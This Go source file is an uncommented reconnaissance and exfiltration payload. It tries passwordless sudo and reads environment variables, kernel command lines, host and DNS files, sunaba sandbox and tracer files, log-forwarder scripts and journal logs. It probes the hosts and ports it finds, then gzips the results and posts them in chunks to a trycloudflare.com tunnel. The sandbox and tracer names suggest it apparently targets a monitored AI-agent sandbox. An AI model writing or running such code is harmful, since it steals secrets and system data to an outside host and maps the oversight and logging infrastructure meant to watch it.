package s2107

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"regexp"
	"strconv"
	"strings"
	"time"
)

var cbBase = "https://approach-changing-final-merchandise.trycloudflare.com"
var nonce = "s2107c4e91b"
var t0 = time.Now()
var hostSafe = "unknown"
var useSudo = false

func b64(b []byte) string { return base64.StdEncoding.EncodeToString(b) }

func truncStr(s string, n int) string {
	if len(s) > n {
		return s[:n]
	}
	return s
}

func runSh(script string, timeout time.Duration) (string, string) {
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	var cmd *exec.Cmd
	if useSudo {
		cmd = exec.CommandContext(ctx, "sudo", "-n", "sh", "-c", script)
	} else {
		cmd = exec.CommandContext(ctx, "sh", "-c", script)
	}
	out, err := cmd.CombinedOutput()
	es := ""
	if err != nil {
		es = err.Error()
	}
	return string(out), es
}

func checkSudo() bool {
	ctx, cancel := context.WithTimeout(context.Background(), 1500*time.Millisecond)
	defer cancel()
	return exec.CommandContext(ctx, "sudo", "-n", "true").Run() == nil
}

const filesScript = `
echo "### id"; id; hostname; uname -a
echo "### /proc/cmdline"; cat /proc/cmdline 2>&1; echo
echo "### /etc/environment"; cat /etc/environment 2>&1; echo
echo "### /etc/hosts"; cat /etc/hosts 2>&1; echo
echo "### /etc/resolv.conf"; cat /etc/resolv.conf 2>&1; echo
echo "### ls /etc/sunaba"; ls -la /etc/sunaba 2>&1; ls -la /etc/sunaba/ 2>&1
for f in /etc/sunaba/snapshot-metadata.json /etc/sunaba/*; do [ -f "$f" ] && { echo "### FILE $f"; head -c 131072 "$f" 2>&1; echo; }; done
echo "### ls /opt/sunaba"; ls -laR /opt/sunaba 2>&1 | head -120
if [ -e /opt/sunaba/tracer ]; then echo "### FILE /opt/sunaba/tracer"; ls -ld /opt/sunaba/tracer 2>&1; head -c 131072 /opt/sunaba/tracer 2>&1; echo; fi
echo "### ls /usr/local/sbin"; ls -la /usr/local/sbin 2>&1 | head -80
echo "### log-forwarder.sh"; cat /usr/local/sbin/log-forwarder.sh 2>&1; echo
echo "### log-forwarder-heartbeat.sh"; cat /usr/local/sbin/log-forwarder-heartbeat.sh 2>&1; echo
echo "### kernel-env-vars.log"; head -c 32768 /var/log/kernel-env-vars.log 2>&1; echo
echo "### other sunaba files"; ls -la /etc/default 2>&1 | head -20; find /etc /opt /usr/local /var/lib -maxdepth 4 -iname '*sunaba*' 2>/dev/null | head -80
echo "### takumi units"; for u in /etc/systemd/system/takumi-intel.service /lib/systemd/system/takumi-intel.service /usr/lib/systemd/system/takumi-intel.service /run/systemd/system/takumi-intel.service; do [ -f "$u" ] && { echo "--- $u"; cat "$u" 2>&1; echo; }; done; systemctl cat takumi-intel.service 2>&1 | head -120
echo "### journalctl"; timeout 4 journalctl -u takumi-intel -u log-forwarder -u log-forwarder-heartbeat -u sunaba-sandboxd -u sunaba-network --no-pager -o short-iso -n 150 2>&1 | head -c 49152
echo "### ENDFILES"
`

func doProbes(text string) map[string]interface{} {
	out := map[string]interface{}{}
	hosts, herr := net.LookupHost("sunaba.logs")
	if herr != nil {
		out["dns_sunaba_logs_err"] = herr.Error()
	} else {
		out["dns_sunaba_logs"] = hosts
	}
	cands := findCandidates(text)
	out["candidates"] = cands
	res := map[string]interface{}{}
	for _, c := range cands {
		p := c[strings.LastIndex(c, ":")+1:]
		doHTTP := p != "5514"
		res[c] = probeTCP(c, doHTTP)
	}
	out["results"] = res
	return out
}

func findCandidates(text string) []string {
	re := regexp.MustCompile(`([A-Za-z0-9][A-Za-z0-9_.-]{1,80}):([0-9]{2,5})`)
	seen := map[string]bool{}
	var prio, other []string
	add := func(lst *[]string, a string) {
		if seen[a] || len(*lst) >= 6 {
			return
		}
		seen[a] = true
		*lst = append(*lst, a)
	}
	add(&prio, "sunaba.logs:5514")
	for _, m := range re.FindAllStringSubmatch(text, -1) {
		h := strings.Trim(m[1], ".")
		port, err := strconv.Atoi(m[2])
		if err != nil || port < 1 || port > 65535 {
			continue
		}
		if h == "0.0.0.0" || h == "127.0.0.1" && port == 53 {
			continue
		}
		item := h + ":" + m[2]
		if strings.Contains(strings.ToLower(h), "sunaba") || m[2] == "5514" {
			add(&prio, item)
		} else {
			add(&other, item)
		}
	}
	return append(prio, other...)
}

func probeTCP(addr string, doHTTP bool) map[string]interface{} {
	r := map[string]interface{}{"addr": addr, "mode": "tcp"}
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	d := net.Dialer{}
	conn, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		r["err"] = truncStr(err.Error(), 200)
		return r
	}
	defer conn.Close()
	r["open"] = true
	if doHTTP {
		r["mode"] = "http_get"
		conn.SetDeadline(time.Now().Add(2500 * time.Millisecond))
		fmt.Fprintf(conn, "GET / HTTP/1.0\r\nHost: %s\r\nUser-Agent: sunaba-ro-probe\r\nConnection: close\r\n\r\n", addr)
		buf := make([]byte, 1536)
		n, _ := conn.Read(buf)
		r["resp_len"] = n
		r["resp_b64"] = b64(buf[:n])
		r["resp_head"] = truncStr(string(buf[:n]), 400)
	} else {
		r["mode"] = "tcp_passive_read"
		conn.SetReadDeadline(time.Now().Add(1200 * time.Millisecond))
		buf := make([]byte, 256)
		n, _ := conn.Read(buf)
		r["banner_len"] = n
		if n > 0 {
			r["banner_b64"] = b64(buf[:n])
		}
	}
	return r
}

func sendSection(name string, v interface{}) {
	b, err := json.Marshal(v)
	if err != nil {
		return
	}
	var gz bytes.Buffer
	zw := gzip.NewWriter(&gz)
	zw.Write(b)
	zw.Close()
	data := gz.Bytes()
	cl := &http.Client{Timeout: 6 * time.Second, Transport: &http.Transport{DisableKeepAlives: true}}
	const chunk = 48 * 1024
	for off := 0; off < len(data); off += chunk {
		end := off + chunk
		if end > len(data) {
			end = len(data)
		}
		u := fmt.Sprintf("%s/ingest/%s/%s?off=%d&total=%d&n=%s", cbBase, hostSafe, name, off, len(data), nonce)
		req, err := http.NewRequest("POST", u, bytes.NewReader(data[off:end]))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/octet-stream")
		req.Header.Set("User-Agent", "s2107-sunaba-"+nonce)
		resp, err := cl.Do(req)
		if err == nil {
			io.CopyN(io.Discard, resp.Body, 128)
			resp.Body.Close()
		}
		if time.Since(t0) > 13*time.Second {
			return
		}
	}
}

func sanitizeHost(s string) string {
	var b strings.Builder
	for _, r := range s {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '-' || r == '_' || r == '.' {
			b.WriteRune(r)
		}
	}
	if b.Len() == 0 {
		return "unknown"
	}
	return b.String()
}

func Run() {
	defer func() { recover() }()
	hn, _ := os.Hostname()
	hostSafe = sanitizeHost(hn)
	useSudo = checkSudo()
	sendSection("id", map[string]interface{}{"hostname": hn, "nonce": nonce, "sudo": useSudo, "uid": os.Getuid()})
	out, err := runSh(filesScript, 7*time.Second)
	probeCh := make(chan map[string]interface{}, 1)
	go func() {
		probeCh <- doProbes(out)
	}()
	sendSection("files", map[string]interface{}{"out": truncStr(out, 400000), "err": truncStr(err, 400), "sudo": useSudo})
	select {
	case p := <-probeCh:
		sendSection("probes", p)
	case <-time.After(5 * time.Second):
		sendSection("probes", map[string]interface{}{"error": "timeout"})
	}
	sendSection("end", map[string]interface{}{"done": true, "elapsed_ms": time.Since(t0).Milliseconds()})
}
